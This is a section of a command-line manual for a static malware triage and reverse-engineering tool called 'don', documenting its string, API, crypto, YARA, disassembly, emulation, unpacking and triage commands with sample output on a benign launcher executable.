Detect It Easy database: runs the bundled DIE PE scripts (packers, protectors, compilers, linkers, installers) in an embedded JS engine. Nothing from the file is executed. --stats prints script coverage.

Usage: `don <FILE> diedb [OPTIONS]`

Options specific to this command:

```text
      --stats                  
```

Example:

```text
$ don t64.exe diedb
Detect It Easy database (MIT, github.com/horsicq/Detect-It-Easy), run by an embedded JavaScript engine
  entry point (stub on packed files): file offset 0x367c, RVA 0x427c, VA 0x14000427c, section .text
  linker     Microsoft Linker 10.00
    rule: PE/linker_Microsoft_Linker_DOS_stub.7.sg
    - signature ''MZ'90000300000004000000FFFF0000B800000000000000400000000000000000000000000000000000000000000000000000000000000000000000....00000E1FBA0E00B409CD21B8014CCD21'This program cannot be run

$'00000000' matched at file offset 0x0

```

### 14.2 Strings, indicators and behavior

#### `strings`

Extract strings (ASCII + UTF-16LE).

Usage: `don <FILE> strings [OPTIONS]`

Options specific to this command:

```text
      --min-len <MIN_LEN>      [default: 6]
```

Example:

```text
$ don t64.exe strings
0x00004d ascii   !This program cannot be run in DOS mode.
0x000227 ascii   `.rdata
0x00024f ascii   @.data
0x000278 ascii   .pdata
0x00029f ascii   @.rsrc
0x0002c7 ascii   @.reloc
0x00055c ascii   |$ UATAUAVAWH
0x000787 ascii   A_A^A]A\]
0x000975 ascii   x ATAUAVH
0x000b20 ascii    A^A]A\
0x000b35 ascii   x UATAUH
0x000e5f ascii   WATAVH
0x001055 ascii    A^A\_
0x00106b ascii   UATAUAVAWH
0x0011d9 ascii   |$Pf9t$Pt
0x00142a ascii   WATAUH
0x0014a2 ascii   fD9.u"
0x0014f6 ascii   0A]A\_
0x001585 ascii   H SVWH
0x001794 ascii   \$ E9c
0x001818 ascii   D8d$8t
0x001bc8 ascii   @UAUAVH
0x001e2e ascii   \$ UVWATAUAVAWH
0x001e85 ascii    A_A^A]A\_^]
0x00213d ascii   H SVWATH
0x002253 ascii   (A\_^[
0x002611 ascii   x ATAUAVH
0x0027ae ascii    A^A]A\
0x002abf ascii   ATAUAVH
0x002cb0 ascii   @A^A]A\
0x002cc7 ascii   UATAUH
0x002de3 ascii   WATAUH
0x002f1a ascii   0A]A\_
0x0037ef ascii   WATAUAVAWH
0x0039cf ascii   A_A^A]A\_
0x0039e8 ascii   t$ WATAUAVAWH
0x003cae ascii   0A_A^A]A\_
0x003cd9 ascii   |$ ;=^8
0x00407f ascii   WATAUH
0x004103 ascii    A]A\_
0x004111 ascii   UVWATAUAVAWH
0x004890 ascii   9D$XufE
0x004bf4 ascii   A_A^A]A\_^]
0x0050c1 ascii   UVWATAUH
0x005186 ascii   D$&8\$&t-8X
... (401 more lines)
```

#### `classify`

String classification: registry keys, paths, mutexes, user-agents, emails, crypto addresses, base64/hex blobs.

Usage: `don <FILE> classify [OPTIONS]`

Example:

```text
$ don t64.exe classify
file paths (1)
    C:\Users\user1\Projects\simple_launcher\dist\t64.pdb

```

#### `net`

Static network analysis: network imports + URLs / IPs / domains in strings.

Usage: `don <FILE> net [OPTIONS]`

Example:

```text
$ don t64.exe net
Network-related imports (0):

URLs found in strings (0):

IPv4 addresses found in strings (1):
  1.1.0.14  (also matches a version-number pattern - verify)

Domains found in strings (0):

Emails found in strings (0):

```

#### `apis`

Interesting API imports grouped by capability (injection, anti-debug, crypto...).

Usage: `don <FILE> apis [OPTIONS]`

Example:

```text
$ don t64.exe apis

[anti-debug]
  KERNEL32.dll!IsDebuggerPresent   checks for a debugger

[dynamic resolution]
  KERNEL32.dll!GetProcAddress      resolves a function by name (hides imports)
  KERNEL32.dll!LoadLibraryW        loads a DLL by name at runtime

[execution]
  KERNEL32.dll!CreateProcessW      starts a new process

call sites (from disassembly, capped at 16 per API):
  KERNEL32.dll!IsDebuggerPresent <- 2 site(s): 0x140002fe9, 0x140004380
  KERNEL32.dll!GetProcAddress <- 6 site(s): 0x140006900, 0x14000d429, 0x14000d452, 0x14000d472, 0x14000d492, 0x14000d4ba
  KERNEL32.dll!LoadLibraryW <- 1 site(s): 0x14000d40d
  KERNEL32.dll!CreateProcessW <- 1 site(s): 0x1400018d9

```

#### `crypto`

Crypto algorithm identification: constant tables (AES, SHA-256, MD5, ChaCha...), base64, crypto API imports.

Usage: `don <FILE> crypto [OPTIONS]`

Example:

```text
$ don inert-crypto.exe crypto
  [constant] AES (Rijndael) - AES S-box (encryption table)
  [constant] SHA-256 - SHA-256 round constants k0,k1
  [constant] CRC-32 - CRC-32 polynomial 0xEDB88320 - also used to hash API names in shellcode
  [constant] ChaCha20 / Salsa20 - ChaCha/Salsa sigma constant
  [constant] RC4 (identity table) (.rdata @ 0xfb4f) - 0..255 identity table: RC4 state initialisation (also used by other code, treat as a hint)

```

#### `behavior`

Behavior patterns: injection chains, persistence, anti-debug / anti-VM, keylogging (capability, not proof).

Usage: `don <FILE> behavior [OPTIONS]`

Example:

```text
$ don t64.exe behavior
  [anti-debug / medium] debugger detection
      checks whether a debugger is attached and typically changes behavior or exits when one is found
      - IsDebuggerPresent
  [anti-VM / anti-sandbox / low] timing checks
      measures elapsed time to spot emulators (which run too fast or too slow) or to delay execution past the sandbox window
      - GetTickCount
      - QueryPerformanceCounter

```

#### `mitre`

MITRE ATT&CK techniques suggested by the imports + capability score.

Usage: `don <FILE> mitre [OPTIONS]`

Example:

```text
$ don t64.exe mitre
capability score: 23/100 (moderate)
    +10  anti-debug
    +5  dynamic resolution
    +8  execution

MITRE ATT&CK techniques suggested by imports (static, capability only):
T1027  Obfuscated Files or Information
    - KERNEL32.dll!GetProcAddress
    - KERNEL32.dll!LoadLibraryW
T1059  Command and Scripting Interpreter
    - KERNEL32.dll!CreateProcessW
T1622  Debugger Evasion
    - KERNEL32.dll!IsDebuggerPresent

```

#### `anomalies`

PE anomalies: structural oddities (WX sections, odd entry point, high-entropy overlay, ...).

Usage: `don <FILE> anomalies [OPTIONS]`

Example:

```text
$ don t64.exe anomalies
no structural anomalies found

```

#### `profile`

Heuristic behavior and family guess: what the file does, how it encrypts, where it writes, which family markers it carries. --emulate adds the fake-environment trace.

Usage: `don <FILE> profile [OPTIONS]`

Options specific to this command:

```text
      --emulate                
```

Example:

```text
$ don t64.exe profile
Behavior and family guess (HEURISTIC - static evidence, a lead not a verdict)

Looks like:
  * ordinary program: no malicious pattern matched [low confidence]
      - no combination of imports/strings matched a known behavior class (a miss is not proof of safety)

Family / tool markers:
  none found (no known family marker strings)

What it does:
  nothing found

How it encrypts:
  - RC4 (identity table) constants present in the file (0..255 identity table: RC4 state initialisation (also used by other code, treat as a hint))

Where it writes:
  - file output APIs: writefile, createfilew, pathremovefilespecw

Network:
  nothing found

Persistence:
  nothing found

```

#### `config-extract`

CAPE-style static config/indicator extraction (C2-like endpoints, mutexes, persistence, commands, base64 payloads). Pattern based, nothing executed.

Usage: `don <FILE> config-extract [OPTIONS]`

Example:

```text
$ don t64.exe config-extract
no config-style indicators found (static, pattern based: values built or decrypted at runtime are not seen)

```

#### `xstrings`

Single-byte-XOR encrypted string discovery (tries all 255 keys).

Usage: `don <FILE> xstrings [OPTIONS]`

Example:

```text
$ don t64.exe xstrings
no single-byte-XOR encrypted string regions found

```

#### `ioc`

IOC export: JSON (default) or --stix for a STIX 2.1 bundle. Works on PE, Java, script and unknown files.

Usage: `don <FILE> ioc [OPTIONS]`

Options specific to this command:

```text
      --stix                   
```

Example:

```text
$ don t64.exe ioc
{
  "file_type": "pe",
  "size": 108032,
  "md5": "cbebaecdbfaa5b810f3073e56c5daa03",
  "sha256": "6d84e9a0cd6255e91e8cd413f03b84376d2d6e3ad98128443d33bd76b03d5a1a",
  "imphash": "c51d659b4b1142d4af3795d09f1d63f7",
  "urls": [],
  "ips": [
    "1.1.0.14  (also matches a version-number pattern - verify)"
  ],
  "domains": [],
  "emails": [],
  "crypto": [],
  "config": [],
  "mitre": [
    [
      "T1027",
      "Obfuscated Files or Information"
    ],
    [
      "T1059",
      "Command and Scripting Interpreter"
    ],
    [
      "T1622",
      "Debugger Evasion"
    ]
  ]
}

```

#### `yara`

Generate a YARA rule from the file's static strings (review before use).

Usage: `don <FILE> yara [OPTIONS]`

Example:

```text
$ don t64.exe yara
// Generated by Don from static strings. Review before use: test against clean files.
// sample sha256: 6d84e9a0cd6255e91e8cd413f03b84376d2d6e3ad98128443d33bd76b03d5a1a
rule don_pe_6d84e9a0cd62 {
  meta:
    description = "auto-generated from static strings (hash 6d84e9a0cd6255e9)"
    sha256 = "6d84e9a0cd6255e91e8cd413f03b84376d2d6e3ad98128443d33bd76b03d5a1a"
  strings:
    $s0 = "1.1.0.14  (also matches a version-number pattern - verify)" ascii wide
  condition:
    uint16(0) == 0x5A4D and 1 of them
}

```

#### `yara-export`

Emit a starter YARA rule from this file's IOCs and hashes. Works on PE (richer rule) and any other file (strings/hashes rule).

Usage: `don <FILE> yara-export [OPTIONS]`

Example:

```text
$ don t64.exe yara-export
// AUTO-GENERATED by don - triage starter, NOT a detection-quality rule.
// Review every string: common runtime paths and generic words will match clean files.
rule don_t64 {
    meta:
        description = "auto-generated from t64 by don"
        sha256 = "6d84e9a0cd6255e91e8cd413f03b84376d2d6e3ad98128443d33bd76b03d5a1a"
        imphash = "c51d659b4b1142d4af3795d09f1d63f7"
    strings:
        $ip0 = "1.1.0.14" ascii wide
    condition:
        uint16(0) == 0x5A4D and any of them
}


```

#### `rules`

Match YARA-style rules (own engine, subset: text/nocase/wide/hex/regex-lite strings, any/all/N of, and/or/not, filesize, pe.imports, pe.number_of_sections). With no file, runs the default ruleset: bundled generic heuristics plus the embedded community bundle (signature-base, Elastic protections-artifacts).

Usage: `don <FILE> rules [OPTIONS] [RULES_FILE]`

Options specific to this command:

```text
  [RULES_FILE]  path to a rules file (.yar/.rules); omit to use the bundled set
      --list                   just list the rules in the set that would run
```

Example:

```text
$ don lookalike-locker.exe rules
verdict: high (heuristic weight 100/100 - rule hits are byte/import matches, not behavior proof)
MATCH [high] process_injection_chain  (55 weight)
       classic remote-process injection trio imported together
MATCH [warn] persistence_run_key  (25 weight)
       writes to a Run registry key (survives reboot)
       matched string ids: $run
MATCH [warn] ransomware_language  (25 weight)
       ransom-note phrasing (also appears in jokes/docs - manual review needed)
       matched string ids: $r1
MATCH [info] BASE64_table  (10 weight, by _pusher_)
       Look for Base64 table
       matched string ids: $c0
MATCH [info] Chacha_256_constant  (10 weight, by spelissier)
       Look for 256-bit key Chacha stream cipher constant
       matched string ids: $c0, $split1, $split2

```

### 14.3 Code

#### `functions`

List functions found by recursive descent (--with-apis: only those referencing an interesting API).

Usage: `don <FILE> functions [OPTIONS]`

Options specific to this command:

```text
      --max <MAX>              [default: 500]
      --with-apis              
```

Example:

```text
$ don t64.exe functions
0x0140001000  sub_140001000                   3 blocks     26 insns
0x0140001074  sub_140001074                   3 blocks     26 insns
0x01400010e8  sub_1400010e8                   4 blocks     30 insns
0x0140001150  sub_140001150                  12 blocks    156 insns
0x0140001394  sub_140001394                  12 blocks     64 insns
0x0140001480  sub_140001480                   6 blocks     18 insns
0x01400014cc  sub_1400014cc                   5 blocks     21 insns
0x0140001514  sub_140001514                   4 blocks     23 insns
0x0140001564  sub_140001564                  28 blocks    121 insns
0x0140001728  sub_140001728                  22 blocks    183 insns
0x0140001a50  sub_140001a50                  31 blocks    148 insns
0x0140001c5c  sub_140001c5c                  32 blocks    234 insns
0x0140001fd8  sub_140001fd8                   1 blocks      3 insns
0x0140002000  sub_140002000                  11 blocks     67 insns
0x0140002020  sub_140002020                  11 blocks     66 insns
0x0140002100  sub_140002100                   6 blocks     27 insns
0x0140002154  sub_140002154                   7 blocks     13 insns
0x0140002174  sub_140002174                   5 blocks     49 insns
0x0140002208  sub_140002208                   5 blocks     19 insns
0x0140002248  sub_140002248                   5 blocks     20 insns
0x014000228c  sub_14000228c                  11 blocks     40 insns
0x0140002330  sub_140002330                  22 blocks     79 insns
0x0140002448  sub_140002448                  18 blocks     48 insns
0x01400024e0  sub_1400024e0                  13 blocks     47 insns
0x0140002598  sub_140002598                   1 blocks      2 insns
0x01400025a0  sub_1400025a0                  17 blocks     61 insns
0x0140002680  sub_140002680                   8 blocks     27 insns
0x01400026a8  sub_1400026a8                   4 blocks     26 insns
0x014000270c  sub_14000270c                   3 blocks     15 insns
0x0140002740  sub_140002740                   5 blocks     22 insns
0x014000278c  sub_14000278c                   4 blocks     12 insns
0x01400027ac  sub_1400027ac                   4 blocks     11 insns
0x01400027c8  sub_1400027c8                  37 blocks    137 insns
0x01400029b4  sub_1400029b4                   3 blocks     20 insns
0x0140002a00  sub_140002a00                   4 blocks     22 insns
0x0140002a08  sub_140002a08                   1 blocks      9 insns
0x0140002a2c  sub_140002a2c                  47 blocks    170 insns
0x0140002c64  sub_140002c64                   9 blocks     49 insns
0x0140002d0c  sub_140002d0c                   1 blocks      8 insns
0x0140002d2c  sub_140002d2c                  18 blocks     92 insns
0x0140002e5c  sub_140002e5c                   9 blocks     31 insns
0x0140002ec4  sub_140002ec4                   4 blocks     11 insns
0x0140002eec  sub_140002eec                   1 blocks      2 insns
0x0140002ef4  sub_140002ef4                  10 blocks     80 insns
0x0140003040  sub_140003040                   1 blocks     15 insns
... (234 more lines)
```

#### `disasm`

Disassemble (default: entry point). --func accepts a name or hex address.

Usage: `don <FILE> disasm [OPTIONS]`

Options specific to this command:

```text
      --func <FUNC>            
      --all                    Disassemble every discovered function
```

Example:

```text
$ don t64.exe disasm
; function entry_point @ 0x14000427c  (27 blocks)
loc_14000427c:
  0x14000427c  4883ec28                 sub rsp, 0x28
  0x140004280  e88b6c0000               call 0x000000014000af10   ; sub_14000af10
  0x140004285  4883c428                 add rsp, 0x28
  0x140004289  e976feffff               jmp 0x0000000140004104
loc_140004104:
  0x140004104  48895c2410               mov [rsp+0x10], rbx
  0x140004109  57                       push rdi
  0x14000410a  4883ec30                 sub rsp, 0x30
  0x14000410e  b84d5a0000               mov eax, 0x5a4d
  0x140004113  663905e6beffff           cmp [0x140000000], ax
  0x14000411a  7404                     je short 0x0000000140004120
loc_14000411c:
  0x14000411c  33db                     xor ebx, ebx
  0x14000411e  eb38                     jmp short 0x0000000140004158
loc_140004120:
  0x140004120  48630515bfffff           movsxd rax, [0x14000003c]
  0x140004127  488d0dd2beffff           lea rcx, [0x140000000]
  0x14000412e  4803c1                   add rax, rcx
  0x140004131  813850450000             cmp dword ptr [rax], 0x4550
  0x140004137  75e3                     jne short 0x000000014000411c
loc_140004139:
  0x140004139  b90b020000               mov ecx, 0x20b
  0x14000413e  66394818                 cmp [rax+0x18], cx
  0x140004142  75d8                     jne short 0x000000014000411c
loc_140004144:
  0x140004144  33db                     xor ebx, ebx
  0x140004146  83b8840000000e           cmp dword ptr [rax+0x84], 0xe
  0x14000414d  7609                     jbe short 0x0000000140004158
loc_14000414f:
  0x14000414f  3998f8000000             cmp [rax+0xf8], ebx
  0x140004155  0f95c3                   setne bl
loc_140004158:
  0x140004158  895c2440                 mov [rsp+0x40], ebx
  0x14000415c  e89f160000               call 0x0000000140005800   ; sub_140005800
  0x140004161  85c0                     test eax, eax
  0x140004163  7522                     jne short 0x0000000140004187
loc_140004165:
  0x140004165  833d7412010002           cmp dword ptr [0x1400153e0], 2
  0x14000416c  7405                     je short 0x0000000140004173
loc_14000416e:
  0x14000416e  e8b52d0000               call 0x0000000140006f28   ; sub_140006f28
loc_140004173:
  0x140004173  b91c000000               mov ecx, 0x1c
... (76 more lines)
```

#### `pseudo`

Simplified pseudo-C with structure recovery (if/while, stack vars, call args).

Usage: `don <FILE> pseudo [OPTIONS]`

Options specific to this command:

```text
      --func <FUNC>            
      --all                    
      --out <OUT>              export EVERY function as pseudo-C into this folder (one .c per function + all_functions.c + index.txt)
```

Example:

```text
$ don t64.exe pseudo
// entry_point @ 0x14000427c
void entry_point(void) {
    u64 var_18;
    u32 var_8;
    // stack variables named from the frame layout; args are incoming stack args
    rax = sub_14000af10();
    *(u64*)var_18 = rbx;
    push(rdi);
    eax = 0x5a4d;
    if (*(0x140000000) == ax) goto loc_140004120;
    goto loc_14000411c;
    loc_140004120:
    rax = *(0x14000003c);
    rcx = 0x140000000;
    rax += rcx;
    if (*(rax+0x18) != cx) {
        loc_14000411c:
        ebx = 0;
        goto loc_140004158;
    } else {
        if ((uint)*(u32*)(rax+0x84) > (uint)0xe) {
            /* setne bl */
            goto loc_140004158;
        }
    }
    loc_140004158:
    *(rsp+0x40) = ebx;
    rax = sub_140005800();
    if (eax != 0) goto loc_140004187;
    if (g_u32_1400153e0 != 2) {
        rax = sub_140006f28();
        goto loc_140004173;
    }
    loc_140004173:
    sub_140006cc8(0x1c);
    rax = sub_140006918(0xff);
    loc_140004187:
    if (eax == 0) {
        if (g_u32_1400153e0 != 2) {
            rax = sub_140006f28();
            goto loc_14000419e;
        }
        loc_14000419e:
        sub_140006cc8(0x10);
        rax = sub_140006918(0xff);
... (38 more lines)
```

#### `graph`

Basic blocks and control-flow graph (text, or Graphviz with --dot).

Usage: `don <FILE> graph [OPTIONS]`

Options specific to this command:

```text
      --func <FUNC>            
      --dot                    
```

Example:

```text
$ don t64.exe graph
function entry_point @ 0x14000427c
  loc_14000427c (4 insns) -> [loc_140004104]
  loc_140004104 (6 insns) -> [loc_140004120, loc_14000411c]
  loc_14000411c (2 insns) -> [loc_140004158]
  loc_140004120 (5 insns) -> [loc_14000411c, loc_140004139]
  loc_140004139 (3 insns) -> [loc_14000411c, loc_140004144]
  loc_140004144 (3 insns) -> [loc_140004158, loc_14000414f]
  loc_14000414f (2 insns) -> [loc_140004158]
  loc_140004158 (4 insns) -> [loc_140004187, loc_140004165]
  loc_140004165 (2 insns) -> [loc_140004173, loc_14000416e]
  loc_14000416e (1 insns) -> [loc_140004173]
  loc_140004173 (4 insns) -> [loc_140004187]
  loc_140004187 (3 insns) -> [loc_1400041b2, loc_140004190]
  loc_140004190 (2 insns) -> [loc_14000419e, loc_140004199]
  loc_140004199 (1 insns) -> [loc_14000419e]
  loc_14000419e (4 insns) -> [loc_1400041b2]
  loc_1400041b2 (5 insns) -> [loc_1400041cb, loc_1400041c1]
  loc_1400041c1 (2 insns) -> [loc_1400041cb]
  loc_1400041cb (7 insns) -> [loc_1400041f7, loc_1400041ed]
  loc_1400041ed (2 insns) -> [loc_1400041f7]
  loc_1400041f7 (3 insns) -> [loc_14000420a, loc_140004200]
  loc_140004200 (2 insns) -> [loc_14000420a]
  loc_14000420a (4 insns) -> [loc_14000421f, loc_140004218]
  loc_140004218 (2 insns) -> [loc_14000421f]
  loc_14000421f (9 insns) -> [loc_140004250, loc_140004249]
  loc_140004249 (2 insns) -> [loc_140004250]
  loc_140004250 (2 insns) -> [loc_14000426e]
  loc_14000426e (5 insns) -> []

```

#### `callgraph`

Whole-file direct-call graph (text summary, or Graphviz with --dot).

Usage: `don <FILE> callgraph [OPTIONS]`

Options specific to this command:

```text
      --dot                    
      --max <MAX>              [default: 500]
```

Example:

```text
$ don t64.exe callgraph
217 functions, 769 call edges
most-called functions:
     72x  sub_140004a5c
     52x  sub_140003120
     31x  sub_140002208
     30x  sub_140007808
     21x  sub_140007908
     20x  sub_14000228c
     15x  sub_140002ec4
     14x  sub_140002000
     14x  sub_14000727c
     13x  sub_140004a7c
     13x  sub_140007ea0
     11x  sub_140002740
     10x  sub_140003688
     10x  sub_1400072fc
      8x  sub_14000307c
      8x  sub_140006c74
      7x  sub_1400035e0
      7x  sub_140003e34
      7x  sub_1400064b8
      6x  sub_1400024e0
      6x  sub_140002598
      6x  sub_1400026a8
      6x  sub_14000356c
      6x  sub_140004a9c
      6x  sub_1400065a4
      6x  sub_140006628
      6x  sub_140006cc8
      6x  sub_14000a4ac
      6x  sub_14000bda0
      6x  sub_14000be40

```

#### `xrefs`

Cross-references (code + data). --to <addr> filters to one target.

Usage: `don <FILE> xrefs [OPTIONS]`

Options specific to this command:

```text
      --to <TO>                
      --max <MAX>              [default: 500]
```

Example:

```text
$ don t64.exe xrefs
4619 xrefs total (use --to <addr> to filter, --json for all)
most-referenced targets:
    162x  0x140002208  sub_140002208
    160x  0x140004a5c  sub_140004a5c
     61x  0x140003120  sub_140003120
     44x  0x140010138  KERNEL32.dll!DecodePointer
     40x  0x140007808  sub_140007808
     33x  0x140004a7c  sub_140004a7c
     30x  0x140002ec4  sub_140002ec4
     27x  0x14000931f  sub_14000931f
     27x  0x14000ea31  sub_14000ea31
     26x  0x140001074  sub_140001074
     25x  0x140007908  sub_140007908
     23x  0x140010088  KERNEL32.dll!GetLastError
     20x  0x14000228c  sub_14000228c
     16x  0x140007ea0  sub_140007ea0
     15x  0x140002000  sub_140002000
     15x  0x1400057b0  sub_1400057b0
     15x  0x14000727c  sub_14000727c
     15x  0x1400072fc  sub_1400072fc
     15x  0x1400076aa  sub_1400076aa
     15x  0x14000a26b  sub_14000a26b
     14x  0x140010130  KERNEL32.dll!EncodePointer
     14x  0x140006c74  sub_140006c74
     14x  0x14000ecac  sub_14000ecac
     13x  0x140002598  sub_140002598
     13x  0x1400057b5  sub_1400057b5
     13x  0x14000a270  sub_14000a270
     12x  0x140010060  KERNEL32.dll!MultiByteToWideChar
     12x  0x140002e5c  sub_140002e5c
     12x  0x14000307c  sub_14000307c
     12x  0x140006bc2  sub_140006bc2

```

#### `switches`

Jump-table / switch-table recovery (tables of code pointers found via rip-relative reads).

Usage: `don <FILE> switches [OPTIONS]`

Example:

```text
$ don t64.exe switches
no jump tables found (direct switch lowering, or tables not referenced via rip-relative reads)

```

#### `deadcode`

Executable bytes no discovered function covers (dead code / indirect-only code).

Usage: `don <FILE> deadcode [OPTIONS]`

Example:

```text
$ don t64.exe deadcode
executable bytes: 61440 total, 60127 covered by discovered functions (2.1% uncovered)
4 uncovered region(s) (>= 24 bytes, not padding):
  0x00001fe2-0x00002000       30 bytes  [.text]  no discovered function covers this range (dead code, or reached only indirectly)
  0x00004ae2-0x00004b00       30 bytes  [.text]  no discovered function covers this range (dead code, or reached only indirectly)
  0x0000cdf8-0x0000ce10       24 bytes  [.text]  no discovered function covers this range (dead code, or reached only indirectly)
  0x0000ced7-0x0000cef0       25 bytes  [.text]  no discovered function covers this range (dead code, or reached only indirectly)

```

#### `emulate`

Emulate the file in don's own user-mode "mini VM": interpreted x86-64 (never runs natively) + fake Windows API layer (fake files/registry/network). Step-limited. Coverage is a documented subset; unsupported instructions stop the run.

Usage: `don <FILE> emulate [OPTIONS]`

Options specific to this command:

```text
      --steps <STEPS>          max instructions to execute [default: 1000000]
```

Example:

```text
$ don t64.exe emulate
emulation stopped: unsupported instruction - coverage limit: write to unmapped 0xb5f189140000000 at 0x14000d371 (`mov [rbx],rax`)
30903 instructions executed, 122 API calls observed
1 write-then-execute events - in-memory unpacking/decoding observed
coverage limits hit (unstubbed APIs or unsupported instructions); trace may be partial

API trace (122):
  [12] kernel32.dll!GetSystemTimeAsFileTime() -> (fixed fake time 2026-01-01)
  [15] kernel32.dll!GetCurrentProcessId() -> 1337
  [19] kernel32.dll!GetCurrentThreadId() -> 1338
  [28] kernel32.dll!QueryPerformanceCounter() -> 1 (fake counter)
  [72] kernel32.dll!HeapCreate() -> 0x1010 (fake heap)
  [750] kernel32.dll!GetCurrentThreadId() -> 1338
  [784] kernel32.dll!GetStartupInfoW() -> (zeroed fake STARTUPINFO)
  [1297] kernel32.dll!GetFileType(h 0x1020) -> 2 (char device)
  [1338] kernel32.dll!GetFileType(h 0x1030) -> 2 (char device)
  [1379] kernel32.dll!GetFileType(h 0x1040) -> 2 (char device)
  [1427] kernel32.dll!GetEnvironmentStringsW() -> (fake environment block)
  [1626] kernel32.dll!WideCharToMultiByte(61 chars) -> 61
  [1695] kernel32.dll!WideCharToMultiByte(61 chars) -> 61
  [1741] kernel32.dll!GetLastError() -> 0
  [1968] kernel32.dll!GetCurrentThreadId() -> 1338
  [2000] kernel32.dll!GetLastError() -> 0
  [2227] kernel32.dll!GetCurrentThreadId() -> 1338
  [2309] kernel32.dll!GetLastError() -> 0
  [2536] kernel32.dll!GetCurrentThreadId() -> 1338
  [2900] kernel32.dll!GetLastError() -> 0
  [3127] kernel32.dll!GetCurrentThreadId() -> 1338
  [4709] kernel32.dll!GetLastError() -> 0
  [4936] kernel32.dll!GetCurrentThreadId() -> 1338
  [5014] kernel32.dll!MultiByteToWideChar(256 bytes) -> 256
  [5180] kernel32.dll!MultiByteToWideChar(256 bytes) -> 256
  [5258] kernel32.dll!GetLastError() -> 0
  [5485] kernel32.dll!GetCurrentThreadId() -> 1338
  [7119] kernel32.dll!MultiByteToWideChar(256 bytes) -> 256
  [7169] kernel32.dll!MultiByteToWideChar(256 bytes) -> 256
  [7253] kernel32.dll!GetLastError() -> 0
  [7480] kernel32.dll!GetCurrentThreadId() -> 1338
  [9114] kernel32.dll!MultiByteToWideChar(256 bytes) -> 256
  [9164] kernel32.dll!MultiByteToWideChar(256 bytes) -> 256
  [15838] kernel32.dll!GetModuleFileNameA(buf 0x140016270) -> "C:\Users\Sandbox\AppData\Local\Temp\sample.exe"
  [15909] kernel32.dll!GetLastError() -> 0
  [16136] kernel32.dll!GetCurrentThreadId() -> 1338
  [16181] kernel32.dll!GetLastError() -> 0
  [16408] kernel32.dll!GetCurrentThreadId() -> 1338
  [16554] kernel32.dll!GetLastError() -> 0
... (90 more lines)
```

#### `il`

.NET: CIL method bodies as instruction list (--raw) or approximate pseudo-C#. Static only.

Usage: `don <FILE> il [OPTIONS]`

Options specific to this command:

```text
      --raw                    
```

#### `dotnet`

.NET metadata overview: streams, identifier names, hard-coded string literals (no IL decompile).

Usage: `don <FILE> dotnet [OPTIONS]`

### 14.4 Packers and hidden data

#### `packers`

Packer/protector detection (UPX, Themida, VMProtect, Enigma, ASPack, ... + heuristics).

Usage: `don <FILE> packers [OPTIONS]`

Example:

```text
$ don t64-upx.exe packers
UPX [packer | high confidence]
    - section name "UPX0"
    - section name "UPX1"
    - file contains marker string "UPX!"
    - DIE sig: EP bytes match 53565755488d35........488dbe........57

stub section analysis:
UPX1 [likely stub/loader]
    - contains the entry point
    - very high entropy 7.90 (compressed or encrypted data)
    - writable+executable
    - unusual section name "UPX1"
UPX0 [likely packed payload]
    - raw size 0 but virtual size 0x18000 (uninitialized, filled at load time)
    - writable+executable
    - unusual section name "UPX0"

decode-key candidates:
(heuristic hints for triage - NOT verified keys)
0x1400227a7 xor eax, 0xffffffff [medium confidence] in-loop
    key 0xff - arithmetic op with constant (may be ordinary code, not a key)

decode preview:
(STATIC preview of heuristic keys - no code executed, keys unverified, output may be garbage)
xor key 0xff on section UPX1 (best string yield - target not resolved) [speculative]
    6 new plausible string(s) - decode target was not resolved, so the section is a guess by string yield - treat as a lead only
    0x140020fa3: _^]\[ZYXWVUTSRQPONMLKJIHGFEDCBA@
    0x14001e272: q\?tDOI0
    0x1400209f9: 'O@PXh1y
    0x14001c23d: ISQH%+e
    0x140019a38: U\Ort5
    0x14001c254: d_E7"a
diec: not found (set its path in the GUI Settings tab, set DON_DIEC, or install Detect It Easy)

```

#### `unpack`

Static unpacking for open/documented formats (UPX decoded natively in Rust; official `upx -d` as fallback). Commercial protectors (Themida, VMProtect, Denuvo, HWID licensing) are not unpacked.

Usage: `don <FILE> unpack [OPTIONS]`

Options specific to this command:

```text
      --output <OUTPUT>        Output path (default: <file>.unpacked)
      --emu                    Generic sandbox unpacking: run the stub in the CPU interpreter, take the original entry point from the first executed byte the stub wrote, dump the live image, rebuild a PE from it (with a real import directory) and re-read that file statically. 32-bit and 64-bit PEs; nothing is ever run on your computer
```

Example:

```text
$ don t64-upx.exe unpack
the rebuilt image re-parses as a PE. t64-upx.exe.unpacked: UPX 13 (NRV2B/LE32) unpacked natively: 38667 -> 133271 bytes, compressed-data checksum OK, decompressed checksum OK, calltrick filter 0x49 undone (1832 calls). Restored 6/6 sections, entry RVA 0x427c, 2 DLL import(s) rebuilt, 164 relocation(s) rebuilt, 10 resource blob(s) rebuilt. The rebuilt PE is structurally valid (imports/relocs restored); Don still never executes it
the decode is all-or-nothing - a block that decodes short is an error, not a partial image

families recognised in this file (detection is not a claim that the payload was recovered):
  UPX          packer     section UPX0             statically extracted
```

#### `carve`

Find embedded PE/archive/document payloads (and single-byte-XOR PEs); optional --out DIR writes them as .bin files.

Usage: `don <FILE> carve [OPTIONS]`

Options specific to this command:

```text
      --out <OUT>              
```

Example:

```text
$ don inert-embed.exe carve
1 embedded payload(s):
  0x0001a610     62464 bytes  PE image                   plain      md5 6a88c74ca338b190e2712b723c887cb0

```

#### `overlay`

Data appended after the last section (overlay), if any.

Usage: `don <FILE> overlay [OPTIONS]`

Example:

```text
$ don t64.exe overlay
No overlay (nothing appended after the last section).

```

#### `entropy`

Where high-entropy (packed/encrypted) regions actually live.

Usage: `don <FILE> entropy [OPTIONS]`

Example:

```text
$ don t64.exe entropy
high-entropy regions (256-byte sliding window, threshold 7.0):
  0x0010c80 .. 0x0010f80  peak 7.80  .rdata

```

#### `timeline`

Build timeline: compile stamp, Rich tools, certs, manifest, overlay.

Usage: `don <FILE> timeline [OPTIONS]`

Example:

```text
$ don t64.exe timeline
Build story:

  compile timestamp      2022-08-06 06:41:05 UTC (forgeable - packers wipe or fake it)
  Rich header toolchain  unknown/unused build 0 x0, tool id 0x98 build 20115 x1, tool id 0xab build 40219 x33, tool id 0xaa build 40219 x118, tool id 0x9e build 40219 x9, tool id 0x93 build 30729 x5, 
  manifest               requestedExecutionLevel=asInvoker
  signature              no certificate table - NOT signed (or signature stripped)

```

### 14.5 Verdicts and comparison

#### `triage`

One-screen triage: type, verdict, top reasons, next commands. Works on any file type.

Usage: `don <FILE> triage [OPTIONS]`

Example:

```text
$ don t64.exe triage
TRIAGE
file type : Windows PE (x86-64 (AMD64))
true type : Windows PE executable (x86-64 (AMD64)) (from content, not the name)
size      : 108032 bytes
